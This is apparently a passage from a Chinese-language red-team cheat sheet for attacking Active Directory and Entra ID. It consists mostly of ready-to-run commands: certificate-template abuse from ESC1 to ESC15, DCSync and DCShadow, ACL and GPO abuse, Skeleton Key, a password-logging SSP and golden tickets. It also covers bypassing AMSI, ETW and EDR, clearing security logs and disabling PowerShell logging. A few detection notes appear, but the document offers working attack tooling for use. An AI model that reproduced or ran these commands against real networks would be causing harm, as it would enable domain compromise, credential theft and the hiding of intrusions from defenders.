### 4.1 AD CS 攻击 (ESC1-ESC15)

**Certipy 最新版 (v5.0.0+):**

```bash
# Certipy 安装
pip install certipy-ad
# 或从源码: https://github.com/ly4k/Certipy

# 完整 ADCS 枚举
certipy find -u [REDACTED-EMAIL] -p password -dc-ip <IP> -vulnerable -stdout

# 仅显示可利用模板
certipy find -u [REDACTED-EMAIL] -p password -dc-ip <IP> -vulnerable | grep "VULNERABLE"
```

#### ESC1 — Enrollee Supplies Subject (经典)

```bash
# 条件: 模板允许 "Supply in the request" + 客户端认证 EKU + 低权限可注册

# 请求证书模拟管理员
certipy req -u '[REDACTED-EMAIL]' -p 'Password123' `
  -dc-ip <IP> -target ca.domain.local `
  -ca 'DOMAIN-CA' -template 'VulnTemplate' `
  -upn '[REDACTED-EMAIL]'

# 用证书认证获取 NT hash
certipy auth -pfx administrator.pfx -dc-ip <IP>
```

#### ESC2 — Any Purpose (无 EKU 限制)

```bash
# 模板没有 EKU 或有 "Any Purpose" EKU
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'NoEKU' `
  -upn '[REDACTED-EMAIL]'
```

#### ESC3 — Enrollment Agent

```bash
# 注册代理证书 -> 代表其他用户注册

# 1) 请求注册代理证书
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'EnrollmentAgent'

# 2) 用代理证书代表管理员注册
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'User' `
  -on-behalf-of 'DOMAIN\Administrator' -pfx 'agent.pfx'
```

#### ESC4 — 模板 ACL 滥用

```bash
# 修改模板以启用 ESC1 条件
certipy template -u '[REDACTED-EMAIL]' -p 'password' `
  -template 'VulnTemplate' -save-old

# 然后按 ESC1 利用
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'VulnTemplate' `
  -upn '[REDACTED-EMAIL]'
```

#### ESC5 — Golden Certificate (PKI ACL 滥用)

```bash
# 对 CA 服务器本身有写权限 -> 伪造任意证书
certipy forge -ca-pfx ca.pfx -upn '[REDACTED-EMAIL]'
```

#### ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

```bash
# CA 配置允许 SAN 注入
certipy ca -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -enable-template 'User'

# 然后直接 ESC1 利用
```

#### ESC7 — CA Officer 滥用

```bash
# 有 ManageCA + 失败的证书请求

# 1) 添加管理员为 CA Officer
certipy ca -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -add-officer 'user'

# 2) 请求证书 (会失败, 但会在 DC 创建请求)
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'User' -upn '[REDACTED-EMAIL]'

# 3) 批准失败的请求
certipy ca -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -issue-request <request_id>

# 4) 检索已批准证书
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -retrieve <request_id>
```

#### ESC8 — NTLM Relay to ADCS HTTP

```bash
# 需要: 中继 NTLM 到 ADCS Web Enrollment

# 1) 启动中继
certipy relay -ca ca.domain.local -template DomainController

# 2) 强制 DC 认证到攻击机
python3 PetitPotam.py -d domain.local attacker_ip dc01.domain.local
```

#### ESC9 — No Security Extension

```bash
# 条件: 模板没有 "msPKI-Enrollment-Flag" 中的 "CT_FLAG_NO_SECURITY_EXTENSION"

# 需要: 知道目标用户的 NTLM hash
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'NoSecurityExt' `
  -upn '[REDACTED-EMAIL]' `
  -sid 'S-1-5-21-XXXX-500'
```

#### ESC10 — Weak Certificate Mapping

```bash
# 条件: DC 配置了弱证书映射 (Subject Alternative Name 映射)

# 利用: 用任意用户证书映射到高权限用户
certipy auth -pfx cert.pfx -dc-ip <IP> -domain domain.local `
  -username administrator
```

#### ESC11 — NTLM Relay to ICPR (RPC)

```bash
# 如果 CA 启用 ICPR (RPC)
certipy relay -ca ca.domain.local -template DomainController -icpr
```

#### ESC12 — YubiHSM Key Extraction

```bash
# 需要: CA 服务器本地管理员权限
# 提取 YubiHSM 密钥
certipy hsm -ca 'DOMAIN-CA' -key <yubihsm_key_id> -pin <yubihsm_pin>
```

#### ESC13 — OID Group Link

```bash
# 利用 OID 到组的映射提权

# 1) 找到有 OID 组链接的模板
certipy find -u '[REDACTED-EMAIL]' -p 'password' `
  -dc-ip <IP> -vulnerable | grep -A 10 "ESC13"

# 2) 注册该模板
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -ca 'DOMAIN-CA' -template 'ESC13Template'

# 3) 认证加入 OID 映射的高权限组
certipy auth -pfx esc13.pfx -dc-ip <IP>
```

#### ESC14 — altSecurityIdentities

```bash
# 利用 altSecurityIdentities 属性进行身份模拟
certipy alt -u '[REDACTED-EMAIL]' -p 'password' `
  -target 'administrator' -dc-ip <IP>
```

#### ESC15 — EKUwu (CVE-2024-49019)

```
关键: 未修补 CA 服务器 + Schema Version 1 模板
影响: 注入任意应用策略到 V1 模板证书
补丁: CVE-2024-49019 - Microsoft 安全更新
```

```bash
# 使用 certipy-merged (zimedev fork - 支持 ESC1-15)
# 安装: pip install certipy-merged

# 请求证书 + 应用策略注入
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  --application-policies "<IP>.4.1.311.20.2.1" `
  -ca 'DOMAIN-CA' -template WebServer `
  -dc-ip <IP> -target ca.domain.local

# 然后用获得的代理证书代表管理员注册
certipy req -u '[REDACTED-EMAIL]' -p 'password' `
  -template User -on-behalf-of 'DOMAIN\Administrator' `
  -pfx 'agent_cert.pfx'
```

#### AD CS 检测规避 (2025)

```bash
# 修改 certipy etype 列表绕过 Defender for Identity PKINIT 检测
# 编辑 certipy/lib/kerberos.py:
# 将 etype = [18, 17] 改为 [23, 18, 17]
# 这会兼容 RC4-HMAC 加密类型, 绕过 MDI PKINIT 检测签名

# 使用 Schannel 认证而非 PKINIT (更隐蔽)
certipy auth -pfx cert.pfx -dc-ip <IP> -username administrator -schannel
```

#### AD CS 全 ESC 速查表

| ESC | 名称 | 面 | 前提 | 影响 |
|-----|------|-----|------|------|
| ESC1 | Enrollee Supplies SAN | 模板 | 用户注册+供给SAN | DA |
| ESC2 | Any Purpose/No EKU | 模板 | 注册任何用途模板 | DA |
| ESC3 | Enrollment Agent | 模板 | 注册代理+代表 | DA |
| ESC4 | 模板 ACL 滥用 | 模板ACL | 写模板权限 | DA |
| ESC5 | Golden Certificate | CA服务器 | CA ACL控制 | 全PKI |
| ESC6 | EDITF_ATTRIBUTESUBJECTALTNAME2 | CA配置 | CA编辑权限 | DA |
| ESC7 | CA Officer 滥用 | CA ACL | ManageCA+ManageCert | DA |
| ESC8 | NTLM Relay to HTTP | 网络 | DC认证可达 | DA |
| ESC9 | No Security Extension | 模板+映射 | 用户NTLM+无安全扩展 | DA |
| ESC10 | Weak Certificate Mapping | DC配置 | 弱映射策略 | DA |
| ESC11 | NTLM Relay to ICPR | 网络 | RPC可达 | DA |
| ESC12 | YubiHSM Key Extraction | CA服务器 | 本地管理员 | 全PKI |
| ESC13 | OID Group Link | 策略 | OID到组映射 | 提权 |
| ESC14 | altSecurityIdentities | 账户 | 写目标属性 | 身份模拟 |
| ESC15 | EKUwu (CVE-2024-49019) | 模板 | V1模板+未修补 | DA |

### 4.2 DCSync / DCShadow

#### DCSync

```bash
# Impacket SecretsDump
impacket-secretsdump -dc-ip <IP> domain.local/administrator:password -just-dc-user krbtgt
impacket-secretsdump -dc-ip <IP> domain.local/administrator:password -just-dc
impacket-secretsdump -dc-ip <IP> -outputfile domain_ntds domain.local/administrator:password

# 仅提取特定用户
impacket-secretsdump -dc-ip <IP> -just-dc-user administrator domain.local/user:password

# 使用 Kerberos
impacket-secretsdump -k -no-pass dc01.domain.local
```

```powershell
# Mimikatz DCSync
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:domain.local /user:administrator

# 逃逸检测: 使用特定复制GUID (非标准)
mimikatz # lsadump::dcsync /domain:domain.local /dc:dc01.domain.local /user:krbtgt /guid:{GUID}
```

**需要权限:** Domain Admins, Enterprise Admins, 或以下权限:
- `DS-Replication-Get-Changes` (GUID: 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2)
- `DS-Replication-Get-Changes-All` (GUID: 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)

**检测:** Event ID 4662 + AccessMask=0x100 + 复制 GUID

#### DCShadow

```powershell
# Mimikatz DCShadow (注册伪造 DC 做 AD 修改)
mimikatz # !+
mimikatz # !token::elevate
mimikatz # lsadump::dcshadow /object:CN=admin,CN=Users,DC=domain,DC=local /attribute:servicePrincipalName /value:test

# Python 替代 (ShutdownRepo)
# https://github.com/ShutdownRepo/dcshadow
python3 dcshadow.py -u admin -p password -dc-ip <IP> `
  -object "CN=admin,CN=Users,DC=domain,DC=local" `
  -attribute "servicePrincipalName" -value "test/evil"
```

### 4.3 AdminSDHolder Abuse

```powershell
# 1) 枚举 AdminSDHolder 当前 ACL
Get-DomainObjectAcl -Identity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" -ResolveGUIDs

# 2) 添加当前用户到 AdminSDHolder (获得未来所有受保护组的完全控制)
# 需要: 对 AdminSDHolder 有 WriteProperty / GenericAll
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" `
  -PrincipalIdentity user -Rights All

# 3) 60 分钟后 (SDProp 周期), ACE 传播到所有受保护组(包括 Domain Admins)

# 更隐蔽: 只添加"写入成员"权限而非 GenericAll
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" `
  -PrincipalIdentity user -Rights WriteMembers

# 4) SDProp 推送到 Domain Admins -> 添加自己
Add-DomainGroupMember -Identity "Domain Admins" -Members user
```

```bash
# Linux 使用 bloodyAD
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  add genericAll 'CN=AdminSDHolder,CN=System,DC=domain,DC=local' user

# 查看 SDProp 时间 (默认每 60 分钟)
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  get object 'CN=AdminSDHolder,CN=System,DC=domain,DC=local' | grep AdminSD
```

### 4.4 ACL 滥用路径

```powershell
# PowerView - 枚举所有 ACL 路径
# 查找每个对象的可写 ACL
Invoke-ACLScanner -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match "GenericAll|WriteProperty|WriteOwner"}

# 常见高危 ACL 路径:
# GenericAll 对用户 -> 重置密码
# GenericAll 对计算机 -> RBCD
# GenericWrite 对用户 -> 写入 SPN (Kerberoast)
# WriteOwner 对组 -> 成为所有者 -> 添加成员
# WriteDACL 对域 -> 授予自己 DCSync 权限
```

```bash
# BloodHound CE v9.x - ACL 路径查询
# 在 GUI 中: Node Info -> "Outbound Control Rights" / "Inbound Control Rights"
```

**BloodHound ACL 攻击自动路径查找:**

```cypher
// 查找所有能重置密码的路径
MATCH p = (m)-[:ForceChangePassword]->(n)
RETURN p

// 查找所有写 ACL 路径
MATCH p = (m)-[:WriteDacl]->(n)
RETURN p

// 查找所有完全控制路径
MATCH p = (m)-[:GenericAll]->(n)
RETURN p

// 查找从可控节点到高价值目标的 ACL 路径
MATCH p = (m {owned:true})-[*1..]->(n {highvalue:true})
WHERE ALL(r IN relationships(p) WHERE type(r) IN 
  ["GenericAll","GenericWrite","WriteOwner","WriteDacl",
   "ForceChangePassword","WriteSPN","AddMember",
   "AddSelf","AllowedToDelegate","AllExtendedRights"])
RETURN p
```

#### ACL 提权实用命令

```powershell
# 有 ForceChangePassword -> 改管理员密码
net user administrator NewPass123 /domain

# 有 GenericAll 对用户 -> 改密码
Set-DomainUserPassword -Identity target_user -AccountPassword $(ConvertTo-SecureString "NewPass123" -AsPlainText -Force)

# 有 WriteSPN 对用户 -> 添加 SPN (Kerberoast)
Set-DomainObject -Identity target_user -Set @{servicePrincipalName="evil/target"}

# 有 WriteOwner 对组 -> 成为所有者 -> 添加成员
Set-DomainObjectOwner -Identity "Domain Admins" -OwnerIdentity user
Add-DomainGroupMember -Identity "Domain Admins" -Members user

# 有 WriteDacl 对域 -> 授予 DCSync
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" -PrincipalIdentity user `
  -Rights DCSync
```

### 4.5 GPO 滥用

```powershell
# 枚举可写的 GPO
Get-DomainGPO | %{
  $gpo = $_; Get-DomainObjectAcl -Identity $gpo.DistinguishedName -ResolveGUIDs | ?{
    $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty"
  }
}

# 使用 SharpGPOAbuse
# 向 GPO 添加计划任务 (以 SYSTEM 运行)
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "EvilTask" `
  --Author domain\user --Command "cmd.exe" --Arguments "/c net localgroup Administrators user /add" `
  --GPOName "Default Domain Controllers Policy"

# 强制更新 GPO (在 DC 上)
gpupdate /force
```

```bash
# NetExec GPO 利用
nxc smb dc01.domain.local -u user -p password -M gpo_abuse -o GPOID=<gpo_id> `
  TASKNAME=EvilTask COMMAND="net localgroup Administrators user /add"

# 手动 GPO -> 文件共享
# GPO 文件在: \\domain.local\SYSVOL\domain.local\Policies\{GPO-ID}\
```

### 4.6 LAPS / LAPSv2 攻击

```powershell
# 读取 LAPS 密码 (需要读 ms-Mcs-AdmPwd 或 msLAPS-EncryptedPassword)
Get-DomainComputer -Identity target_computer -Properties ms-Mcs-AdmPwd, msLAPS-EncryptedPassword

# PowerView LAPS
Get-DomainObject -LDAPFilter "(ms-Mcs-AdmPwd=*)" -Properties ms-Mcs-AdmPwd, name

# LAPSToolkit (专用)
Import-Module .\LAPSToolkit.ps1
Get-LAPSComputers

# LAPSv2 解密 (如果加密存储)
# 需要: 计算机的 DPAPI 密钥或 LAPS 加密证书私钥
```

```bash
# NetExec LAPS 读取
nxc ldap dc.domain.local -u user -p password -M laps

# CrackMapExec (旧)
cme ldap dc.domain.local -u user -p password -M laps

# BloodHound LAPS 查询
MATCH (c:Computer) WHERE c.haslaps=true RETURN c.name, c.msMcsAdmPwd

# bloodyAD LAPS 读取
bloodyAD --host dc01.domain.local -d domain.local -u user -p password `
  get search --filter "(ms-Mcs-AdmPwd=*)" --attr ms-Mcs-AdmPwd
```

---

## 5. 持久化

### 5.1 Golden SAML (Azure AD / Entra ID)

**原理:** 窃取 AD FS 令牌签名证书 -> 伪造 SAML 断言 -> 绕过 MFA + 条件访问

```powershell
# 1) 提取 AD FS 令牌签名证书私钥
# 需要在 AD FS 服务器上 (通常是独立服务器)
mimikatz # crypto::certificates /export /systemstore:local_machine /store:MY /name:"ADFS Signing"

# 2) 提取到 pfx
# 或从 AD FS 配置数据库提取
Get-AdfsCertificate -CertificateType Token-Signing | Select-Object *

# 3) 使用 AADInternals 伪造 SAML 令牌
Install-Module AADInternals
# ... 使用证书创建 SAML 断言
```

**2025-2026 更新 - Silver SAML (Semperis 发现):**

```
Silver SAML:
- 不需要 AD FS 证书! 从 Entra ID 内部伪造
- 针对使用 Entra ID 作为 IdP 的应用 (如 Salesforce)
- 利用组织从 AD FS 到 Entra ID 迁移中的证书管理坏习惯

检测: Elastic 规则 - 监控 "Set domain authentication" 和 "Set federation settings on domain"
```

### 5.2 Skeleton Key (万能钥匙)

```powershell
# Mimikatz - 需要 DC 本地管理员权限
mimikatz # privilege::debug
mimikatz # misc::skeleton key_here

# 默认万能密码: mimikatz (如果未指定)
# 注入到 LSASS, 对所有域账户生效

# 清理 (重启 DC)
# 需重新注入

# 绕过检测: 使用自定义密钥而非默认
mimikatz # misc::skeleton MyCustomKey123!

# 使用万能密码登录
net use \\dc01.domain.local /user:Administrator MyCustomKey123!
```

### 5.3 DSRM (Directory Services Restore Mode)

```powershell
# 提取 DSRM 密码 (需要 DC 上本地管理员)
mimikatz # lsadump::sam
# DSRM 密码在 SAM 中

# 修改 DSRM 登录行为 (允许网络登录)
# 默认 DSRM 只能本地控制台登录
New-ItemProperty "HKLM:\System\CurrentControlSet\Control\Lsa" `
  -Name "DsrmAdminLogonBehavior" -Value 2 -PropertyType DWORD

# 之后可用 DSRM 密码进行网络认证
net use \\dc01\admin$ /user:dc01\administrator <DSRM_PASSWORD>

# 注意: DSRM 密码在每个 DC 上不同!
```

### 5.4 AdminSDHolder + SDProp

```powershell
# 在 AdminSDHolder 上添加后门 ACE
# SDProp 每 60 分钟运行, 将 ACL 传播到所有受保护组

# 添加隐藏后门用户到 AdminSDHolder
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" `
  -PrincipalIdentity backdoor_user -Rights All

# 或更隐蔽: 只添加写成员权限
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=domain,DC=local" `
  -PrincipalIdentity backdoor_user -Rights WriteMembers

# 强制立即运行 SDProp (不等待 60 分钟)
# 在域控上:
Invoke-Command -ComputerName dc01 -ScriptBlock {
  Invoke-SDPropagation -DomainDN "DC=domain,DC=local"
}
```

### 5.5 Custom SSP (Security Support Provider)

```powershell
# 注册自定义 SSP -> 捕获所有明文密码
# 需要: DC 本地管理员权限

# Mimikatz 注入
mimikatz # privilege::debug
mimikatz # misc::memssp

# 效果: 文件 C:\Windows\System32\mimilsa.log
# 记录所有本地登录或远程登录的明文密码

# 持久化 (注册为系统 SSP)
# 修改注册表:
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0mimilib" /f
# 重启后持久生效
```

### 5.6 SID History 注入

```powershell
# 添加 SID History 到普通用户 (模仿企业管理员)
# 需要: Domain Admin / Enterprise Admin
mimikatz # kerberos::golden /user:NormalUser /domain:domain.local `
  /sid:S-1-5-21-CHILD_DOMAIN `
  /sids:S-1-5-21-ROOT_DOMAIN-519 /krbtgt:<krbtgt_hash> /ptt

# 或使用 DSInternals (需要 NTDS 重启 - 不推荐生产)
# Add-ADDBSidHistory ...

# Neteyed 检查 SID History
Get-DomainUser -Properties samaccountname, sidhistory | `
  Where-Object {$_.sidhistory -ne $null}
```

**跨林 SID History 限制:**
- 同林父子域: SID History 工作, 无 SID 过滤
- 跨林: RID < 1000 被过滤 (阻止内置组), RID >= 1000 有效
- 单向入站信任: SID 过滤强制, 不可用

---

## 6. 防御绕过

### 6.1 AMSI Bypass (2025-2026)

**最新绕过技术: AMSI Shim (模块加载劫持)**

```
原理: 在 PowerShell/CLR 加载 amsi.dll 之前, 替换为恶意存根
效果: 完全绕过 AMSI 扫描, 不触发内存补丁检测
优点: AMSITrigger 无法检测到 - 因为签名扫描从未发生
```

```powershell
# AMSI Shim - 加载劫持 (2026 新技术)
# 先创建存根 DLL -> 放在 amsi.dll 搜索路径前
# 或使用环境变量:
$env:COMPLUS_VERSION = "v4.0.30319"
[System.Reflection.Assembly]::LoadFile("C:\Windows\example.com\Framework64\v4.0.30319\System.Management.Automation.dll")

# AMSI 内存补丁 (经典, 但已被多数 EDR 检测)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# 零宽度字符混淆 (绕过基于签名的 AMSI)
# 在关键函数名中插入零宽度连接符 (ZWJ/U+200D)
# 例: 在 "Amsi"+"Scan"+"Buffer" 间插入 ZWJ
```

```csharp
// C# AMSI Patch (硬件断点 + VEH - 2025 Empire v6.5 PatchlessAMSI)
// 使用 Vectored Exception Handler + Hardware Breakpoints
// 不修改 amsi.dll 代码, 不下钩子

// 直接系统调用 (绕过用户态 API 钩子)
// 使用手工编写的 syscall 汇编
[Bypass]
mov rax, <syscall_number>
syscall
ret
```

**Empire v6.6.0 BOF AMSI 绕过模块:**

```
# 全自动 AMSI + ETW 补丁/检查/恢复
bofroast (BOF 模式 Kerberoast - 不需要 .NET CLR)
patchit (一体化 AMSI + ETW patch)
unhook (刷新 DLL 移除 EDR 钩子)
inject_amsi_bypass (远程进程 AMSI 绕过 via syscalls)
```

### 6.2 EDR Evasion (AD 上下文)

**关键策略:**

```
1. LOLBAS 滥用 (84% 的 2025 攻击使用)
   - InstallUtil.exe, MSBuild.exe, mshta.exe, regsvr32.exe, rundll32.exe
   - 签名二进制 -> EDR 信任

2. .NET 反射加载 (不落地)
   - 使用 [System.Reflection.Assembly]::Load 加载远程/编码程序集
   - EDR 无法扫描磁盘

3. BOF (Beacon Object File)
   - C 编译的轻量级对象文件, 在 C2 进程中运行
   - 不产生新进程, 不触及 disk, 不调用 PowerShell

4. 直接系统调用 (Syscalls)
   - 手写汇编绕过 EDR userland hooks
   - 用于 LSASS 读取, 令牌操作

5. ETW 补丁
   - 修补 ntdll!EtwEventWrite -> 使 ETW 事件完全沉默
   - 结合 AMSI 补丁 -> 日志盲区

6. 加密隧道
   - 使用 Kerberos/NTLM/TLS 加密隐藏横向移动
   - EDR 面对加密流量有基本缺陷
```

### 6.3 日志绕过 (Event ID 抑制)

```powershell
# 清除安全日志 (需要管理员权限)
wevtutil cl security

# 仅清除特定时间范围的日志
wevtutil cl security /rd:true /q:"*[System[TimeCreated[timediff(@SystemTime) <= 86400000]]]"

# 禁用 PowerShell 日志 (模块/脚本块/转录)
# 注册表:
reg add HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f

# Empire v6.6.0 - 清除命令历史 + 损害历史记录
# Impair command history logging (T1562.003)
```

**特定 AD 事件绕过:**

| 事件 ID | 描述 | 绕过方法 |
|---------|------|----------|
| 4662 | ACL 审计 | 使用 DCSync 特殊 GUID, 不在 ACL 审计范围内 |
| 4768 | TGT 请求 | Diamond Ticket 模拟正常请求 |
| 4769 | TGS 请求 | Silver Ticket 不产生 TGS 请求 |
| 5136 | 目录修改 | DCShadow 绕过正常审计路径 |
| 8004 | NTLM 认证 | 使用 LOCAL_CALL 标志修改 (CVE-2025-54918) |

### 6.4 LOLBAS for AD

```
常用 LOLBAS 列表 (适用于 AD 操作):

certreq.exe    - 请求/提交 ADCS 证书
cscript.exe    - 执行 VBS/JS
dllhost.exe    - COM 执行
dnscmd.exe     - DNS 记录操作 (可用于跨域攻击)
dsget.exe      - 目录服务查询
dsquery.exe    - 目录服务搜索 (内置 AD 枚举)
esentutl.exe   - NTDS.dit 提取
expand.exe     - 解压文件
extrac32.exe   - CAB 提取
findstr.exe    - 搜索文件内容 (可用于 SYSVOL 搜索)
icacls.exe     - ACL 管理
msbuild.exe    - 编译 C# 项目
mshta.exe      - HTA 执行
net.exe        - 网络/AD 管理 (/user, /domain)
nslookup.exe   - DNS 查询 (SRV 记录发现)
powershell.exe - 几乎所有操作
reg.exe        - 注册表操作 (SSP 持久化)
regsvr32.exe   - COM 注册/执行
rundll32.exe   - DLL 执行
sc.exe         - 服务创建/管理
schtasks.exe   - 计划任务
wmic.exe       - WMI 查询/执行
```

---

## 7. 云 AD (Entra ID / Azure AD) 攻击

### 7.1 Azure AD Connect / Entra ID Connect 攻击

**攻击面变化 (2025):**

```
关键变化: Microsoft 已将连接器账户从密码认证迁移到证书/应用认证
旧技术 Get-AADIntSyncCredentials 已失效
新技术需要: 从 Entra Connect 服务器提取证书
```

#### ADSyncCertDump (证书提取)

```bash
# 需要: Entra Connect 服务器管理权限
# 工具: https://github.com/Dirk-jan/ADSyncCertDump

.\ADSyncCertDump.exe <thumbprint> <client_id> <tenant_id>

# 提取的证书可用于持久化和处理同步配置数据
# 限制: 2024年8月起, 非交互证书会话仅限于 Synchronization.ReadWrite.All
```

#### SyncJacking (硬匹配滥用 - CVSS 严重)

```
发现者: Tomer Nahum (Semperis)
状态: MSRC 确认为严重漏洞, 2026年3月强制修复
影响: 接管任何同步账户, 包括全局管理员
特征: 无本地 AD 日志, 极少的 Entra ID 日志
```

```
攻击链:
1) 攻击者获得 Write-All-Properties 或 GenericWrite 对一个未同步 AD 账户的权限
2) 攻击者有 Delete 权限对一个已同步 AD 账户
3) 复制目标的 mS-DS-ConsistencyGuid 和 UPN 到恶意账户
4) 删除原始本地目标
5) 强制同步周期 -> 云身份重映射到攻击者控制账户
6) 密码哈希同步 -> 云密码被覆盖为攻击者密码
7) 以原始用户 (包括全局管理员) 身份登录 M365/Azure
```

**防御/缓解:**
- 2026年3月后更新 Entra Connect v2.5.79.0+ 自动阻止
- 启用硬匹配接管禁用
- 所有同步用户启用 MFA

#### Soft Matching 滥用

```bash
# 利用 SMTP/UPN 匹配
# 在本地 AD 创建用户:
# UPN = [REDACTED-EMAIL]
# 同步后 -> 接管云身份

# 阻止方法: 禁用 soft matching
```

#### PTA (Pass-Through Authentication) 代理攻击

```bash
# 提取 PTA 代理证书 -> 设置恶意 PTA 代理
# 拦截所有通过 PTA 的认证凭据

# 检测: 监控对 CAPI 密钥的可疑访问
```

#### Seamless SSO 密钥操作 (Black Hat USA 2025)

```powershell
# 注入/轮换 Seamless SSO Kerberos 密钥
# 攻击者控制密钥 -> 持久远程访问
# 使用提取的同步证书 + 伪造认证令牌
# 绕过 MFA + 条件访问策略
```

### 7.2 跨租户攻击

#### CVE-2025-55241 — Actor Token 滥用 (CVSS 10.0)

```
发现者: Dirk-jan Mollema (Outsider Security)
补丁: 2025年7月17日
严重性: CVSS 10.0 - 未经认证的远程攻击
原理: 
  - Entra ID 内部的 Actor Token (JWT 服务间令牌)
  - 旧 Azure AD Graph API 租户验证逻辑缺陷
  - Actor Token 未验证来源租户

攻击链:
1) 查询受害者租户的访客用户 -> 提取 netId 和 homeTenantId
2) 从攻击者自己的租户构造 Actor Token
3) 重放到受害者主租户 -> 模拟任意用户 (包括全局管理员)
4) 绕过 MFA + 条件访问 + 风险认证
5) 从沦陷租户 -> 传播到所有访客用户的主租户 -> 指数级跨租户扩散

教训: 传统登录日志无法检测 Actor Token 流
```

#### SP Hijacking (Exchange Online 服务主体滥用)

```
发现: Datadog Security Labs, 2025年1月报告
Microsoft 分类: "预期行为" (非漏洞)
权限需要: Application Administrator / Cloud Application Administrator / Application.ReadWrite.All

步骤:
1) 劫持内置 Office 365 Exchange Online SP (Client ID: 00000002-0000-0ff1-ce00-000000000000)
2) 此 SP 有 Domain.ReadWrite.All -> 注册新域名
3) 通过 DNS TXT 验证
4) 配置与恶意证书的联合
5) 为任何混合用户伪造 SAML 令牌 (包括全局管理员)
6) 访问 M365 门户, Azure 门户 -> 含 MFA 声明 -> 不需要用户密码

本质: "概念上同 Golden SAML" (Datadog) - 完全通过 Entra ID 自身应用模型实现
```

### 7.3 混合横向移动 (Dirk-jan Mollema, Black Hat USA 2025)

| 技术 | 描述 | 利用条件 |
|------|------|----------|
| S2S Actor Tokens | 未签名 OAuth 令牌, 24小时有效, 来自 Exchange 混合部署 | 访问混合 Exchange 服务器 |
| Soft Matching 账户接管 | 云 UPN 通过本地属性碰撞劫持 | WriteProperty 权限在本地 AD |
| 条件访问后门 | 同步账户修改 CA 策略, 禁用 MFA | 本地管理员 -> 同步账户控制 |
| Exchange 联合元数据修改 | 修改 `federatedIdpMfaBehavior` 绕过 MFA | AD FS 妥协 |

### 7.4 跨林/跨域攻击

#### SID History 注入 + 黄金/钻石票据

```powershell
# Rubeus 钻石票据 + SID History (跨域)
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator `
  /ticketuserid:500 /sids:S-1-5-21-<PARENT_DOMAIN>-512 `
  /krbkey:<krbtgt_aes256> /nowrap /ptt

# Mimikatz 黄金 + SID History
mimikatz # kerberos::golden /user:Administrator `
  /domain:CHILD.DOMAIN.LOCAL /sid:S-1-5-21-CHILD `
  /krbtgt:<hash> /sids:S-1-5-21-PARENT-519 /ptt
```

```bash
# Impacket raiseChild.py (父域自动提权)
raiseChild.py -target-exec <PARENT_DC_IP> CHILD.LOCAL/admin_user

# Impacket ticketer.py 跨域
ticketer.py -nthash <krbtgt_nt> -domain-sid S-1-5-21-CHILD `
  -domain CHILD.LOCAL -extra-sid S-1-5-21-PARENT-519 administrator
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass CHILD.LOCAL/[REDACTED-EMAIL]
```

#### 信任账户攻击 (2025 新技术 - itm8 研究)

```
原理: 域B信任域A -> 域A中创建信任账户 B$
域B的管理员可提取信任密钥 -> 以 A\B$ 身份认证到域A
B$ 是 Domain Users 成员 -> 可进行多种操作

重要性:
- 单向信任也可用 (信任->被信任方向)
- SID 过滤/禁用 SID History/TGT 委派禁用都不影响
- Domain Users 可做: AD 枚举, Kerberoast, DNS 记录创建, 计算机加入, 证书模板利用

检测: 监控信任账户 (*$) 的 TGT 请求 (Event ID 4768) 或登录事件 (Event ID 4624)
```

```bash
# 提取信任密钥
mimikatz lsadump::dcsync /domain:example.com /guid:<trustedDomain_guid>
mimikatz "lsadump::trust /patch"

# 伪造林间 TGT
Rubeus.exe asktgt /user:PARTNER$ /domain:example.com `
  /dc:example.com /rc4:<hash> /nowrap

# 请求服务票据
Rubeus.exe asktgs /service:cifs/example.com `
  /dc:example.com /ticket:<base64_tgt> /nowrap
```

#### AORTA 攻击 (SpecterOps, June 2025)

```
"Account Operators Replicating Trust Attack"

关键发现: Account Operators 组的成员可以:
1) 将用户添加到 "Incoming Forest Trust Builders" 和 "DnsAdmins" 组
2) 创建入站森林信任 (使用 TGT 委派)
3) 为信任域创建 DNS 条件转发器 -> 攻击者控制的域
4) 强制目标 DC 认证 -> 捕获 TGT
5) 用 TGT -> DCSync -> 完整域沦陷

关键: Incoming Forest Trust Builders 不受 AdminSDHolder 保护!
BloodHound 中显示为 "MemberOf" -> "Incoming Forest Trust Builders"
